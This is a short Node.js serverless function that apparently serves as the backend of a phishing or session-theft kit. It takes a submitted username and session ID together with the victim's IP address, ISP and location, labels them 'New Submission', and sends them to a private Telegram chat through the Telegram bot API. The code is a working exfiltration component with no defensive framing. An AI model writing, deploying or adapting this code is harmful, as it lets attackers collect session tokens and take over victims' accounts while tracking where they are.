const fetch = require('node-fetch');

exports.handler = async (event, context) => {
  if (event.httpMethod !== 'POST') return { statusCode: 405, body: 'Only POST' };
  try {
    const { username, sessionId, lang, locationData = {} } = JSON.parse(event.body);
    const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
    const CHAT_ID = process.env.TELEGRAM_CHAT_ID;
    if (!BOT_TOKEN || !CHAT_ID) return { statusCode: 500, body: 'Config missing' };
    let message = `🎯 New Submission (${lang})\n\n👤 Username: ${username}\n🔑 Session ID: ${sessionId}\n\n📍 Location:\n${locationData.flag || '🏳️'} Country: ${locationData.country || 'Unknown'}\n🏙️ City: ${locationData.city || 'Unknown'}, ${locationData.region || 'Unknown'}\n🌐 IP: ${locationData.ip || 'Unknown'}\n🔌 ISP: ${locationData.isp || 'Unknown'}`;
    if (message.length > 4000) {
      const formData = new FormData();
      formData.append('chat_id', CHAT_ID);
      formData.append('document', new Blob([message]), `sub_${Date.now()}.txt`);
      formData.append('caption', `${locationData.flag || '🏳️'} New: ${username} from ${locationData.ip || 'Unknown'}`);
      await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendDocument`, { method: 'POST', body: formData });
    } else {
      await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ chat_id: CHAT_ID, text: message })
      });
    }
    return { statusCode: 200, body: JSON.stringify({ success: true }) };
  } catch (error) {
    console.error(error);
    return { statusCode: 500, body: 'Failed' };
  }
};
